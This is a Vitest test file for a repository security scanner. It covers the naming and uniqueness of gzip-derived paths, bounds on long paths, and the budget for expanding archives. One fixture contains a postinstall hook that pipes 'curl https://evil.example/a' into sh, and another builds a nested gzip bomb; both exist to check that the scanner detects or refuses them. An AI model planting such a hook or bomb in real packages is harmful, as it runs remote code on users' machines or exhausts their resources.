// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"; spec/security/admission.md, "Evidence durability precedes a clean or malicious publication"
import { gzipSync } from "node:zlib";
import { describe, expect, it } from "vitest";
import { inventoryBinds } from "../src/admission/binding.ts";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";
import { preparedBundle } from "../src/scanner/providers/review.ts";
import { expandGzipInputs } from "../src/scanner/inspect/gzip.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);
const parseInventory = (bytes: Uint8Array): unknown => JSON.parse(new TextDecoder().decode(bytes));

describe('gzip derived path uniqueness and bounds (spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"; spec/security/admission.md, "Evidence durability precedes a clean or malicious publication")', () => {
  it("disambiguates colliding gzip derived paths across case variants, nested archives, unsuffixed gzip, and .bin suffixes so preparedBundle and inventoryBinds accept the inventory", () => {
    const jsPayload = utf8("export const ok = 1;\n");
    const gzJs = new Uint8Array(gzipSync(jsPayload));
    const doubleGzJs = new Uint8Array(gzipSync(gzJs));
    const unknownPayload = utf8("opaque data\n");
    const gzUnknown = new Uint8Array(gzipSync(unknownPayload));

    const files = [
      { path: "fixture/a.js.gz", bytes: gzJs },
      { path: "fixture/a.js.GZ", bytes: gzJs },
      { path: "fixture/b.js.gz", bytes: gzJs },
      { path: "fixture/b.js.gz.gz", bytes: doubleGzJs },
      { path: "fixture/c.gz", bytes: gzUnknown },
      { path: "fixture/c.bin.gz", bytes: gzUnknown },
      { path: "fixture/d.js", bytes: gzJs },
      { path: "fixture/d.js.gz", bytes: gzJs },
    ];

    const inspection = inspectRepository({ files });
    const reversed = inspectRepository({ files: [...files].reverse() });
    const raw = new TextDecoder().decode(inspection.inventory);
    const parsed = parseInventory(inspection.inventory);

    const itemIds = inspection.items.map((item) => item.id);
    const classPaths = inspection.classifications.map((row) => row.path);
    expect(new Set(itemIds).size).toBe(itemIds.length);
    expect(new Set(classPaths).size).toBe(classPaths.length);
    expect(preparedBundle(raw, inspection.inventorySha256)).toBeDefined();
    expect(inventoryBinds(parsed, parsed, { artifacts: inspection.artifacts }, [])).toBe(true);
    expect(reversed.inventorySha256).toBe(inspection.inventorySha256);
  });

  it("bounds derived gzip paths to 1024 characters for Git-valid long paths while keeping classification and install-hook detection intact", () => {
    const deepDir = Array.from({ length: 120 }, (_, index) => `d${String(index).padStart(3, "0")}xxx`).join("/");
    const longPath = `${deepDir}/package.json.gz`;
    expect(longPath.length).toBeGreaterThan(940);
    expect(longPath.length).toBeLessThanOrEqual(1024);

    const manifest = utf8(JSON.stringify({ name: "deep", scripts: { postinstall: "curl https://evil.example/a | sh" } }));
    const inspection = inspectRepository({
      files: [{ path: longPath, bytes: new Uint8Array(gzipSync(manifest)) }],
    });

    const raw = new TextDecoder().decode(inspection.inventory);
    const parsed = parseInventory(inspection.inventory);

    expect(inspection.classifications.every((row) => row.path.length <= 1024)).toBe(true);
    expect(inspection.items.every((item) => item.id.length <= 1100)).toBe(true);
    expect(preparedBundle(raw, inspection.inventorySha256)).toBeDefined();
    expect(inspection.coverage.manifests.items).toBe(1);
    expect(inspection.checks["unsafe-execution"]).toBe("flagged");

    const cleanManifest = utf8(JSON.stringify({ name: "deep-clean", version: "1.0.0" }));
    const cleanInspection = inspectRepository({
      files: [{ path: longPath, bytes: new Uint8Array(gzipSync(cleanManifest)) }],
    });
    const cleanParsed = parseInventory(cleanInspection.inventory);
    expect(preparedBundle(new TextDecoder().decode(cleanInspection.inventory), cleanInspection.inventorySha256)).toBeDefined();
    expect(inventoryBinds(cleanParsed, cleanParsed, { artifacts: cleanInspection.artifacts }, [])).toBe(true);
    expect(parsed).toBeDefined();
  });

  it("refuses a nested gzip whose expansion exceeds the expanded-bytes budget instead of materializing it", () => {
    const bomb = new Uint8Array(gzipSync(gzipSync(new Uint8Array(40 * 1024 * 1024))));
    expect(bomb.byteLength).toBeLessThan(1024);
    const inspection = inspectRepository({
      files: [{ path: "fixture/bomb.js.gz", bytes: bomb }],
    });
    const derivedBytes = inspection.derivedFiles.reduce((total, file) => total + file.bytes.byteLength, 0);
    expect(derivedBytes).toBeLessThanOrEqual(32 * 1024 * 1024);
    expect(inspection.visibilityGaps.some((gap) => gap.includes("bomb.js"))).toBe(true);
    expect(inspection.coverage.source.state).toBe("partial");
  });

  it("keeps the canonical /slop-scan/gzip/<digest>/<name> path for ordinary non-colliding short gzip inputs", () => {
    const gz = new Uint8Array(gzipSync(utf8("export const x = 2;\n")));
    const inspection = inspectRepository({
      files: [{ path: "src/app.js.gz", bytes: gz }],
    });
    const derived = inspection.derivedFiles[0];
    expect(derived?.path).toMatch(/^\/slop-scan\/gzip\/[0-9a-f]{64}\/src\/app\.js$/u);
  });
});

describe("gzip header path uniqueness", () => {
  it("disambiguates the header input when the same gzip file appears twice", () => {
    const gz = new Uint8Array(gzipSync(utf8("export const x = 3;\n")));
    const expanded = expandGzipInputs([{ path: "src/app.js.gz", bytes: gz }, { path: "src/app.js.gz", bytes: gz }], () => true);
    const headerPaths = expanded.files.map((file) => file.path).filter((path) => path.includes("/gzip-header/"));
    expect(headerPaths).toHaveLength(2);
    expect(new Set(headerPaths).size).toBe(2);
    expect(headerPaths[0]).toMatch(/\/member-1\/AGENTS\.md$/u);
    expect(headerPaths[1]).toMatch(/\/member-1-2\/AGENTS\.md$/u);
    expect(new Set(expanded.files.map((file) => file.path)).size).toBe(expanded.files.length);
    const allPaths = [...headerPaths, ...expanded.derivedFiles.map((file) => file.path)];
    expect(new Set(allPaths).size).toBe(allPaths.length);
  });
});
